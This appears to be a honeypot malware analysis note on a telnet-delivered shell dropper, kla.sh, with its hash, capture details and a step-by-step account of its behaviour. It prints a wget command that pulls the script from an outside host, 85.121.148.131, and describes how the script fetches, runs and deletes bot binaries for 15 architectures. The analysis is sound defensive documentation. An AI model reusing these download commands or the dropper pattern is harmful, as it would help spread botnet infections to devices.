# 12 — Telnet `kla.sh` 15-Arch Dropper (`85.121.148.131`)

## Summary
- **File**: `kla.sh` (`3,274 B`, POSIX shell script with CRLF)
- **SHA-256**: `e822f5ecc9c6ca5e8bce8a3d97cfbddd65fe4ed05488e27f9390903163364524`
- **Capture**: `2026-12-05T20:42:11.255Z` on the `telnet` honeypot (`root`) from `213.193.244.210`
- **Command**: `wget -O kla.sh http://85.121.148.131/bins/kla.sh`

## Behavior
1. Tries to change into `/tmp`, `/var/run`, `/mnt`, `/root` or `/`.
2. Runs `wget` and `curl -L` in sequence against `http://85.121.148.131/bins/net.<arch>`, saving to `net_bot`, setting `chmod 777 net_bot`, running `./net_bot net.<arch>` and exiting on the first success.
3. **15 target architectures**: `x86_64`, `x86`, `mips`, `mpsl`, `arm`, `arm5`, `arm6`, `arm7`, `ppc`, `m68k`, `sh4`, `spc`, `arc`, `i686`, `i486`.
4. Upon completion it removes `net_bot` and `net_http.sh`.
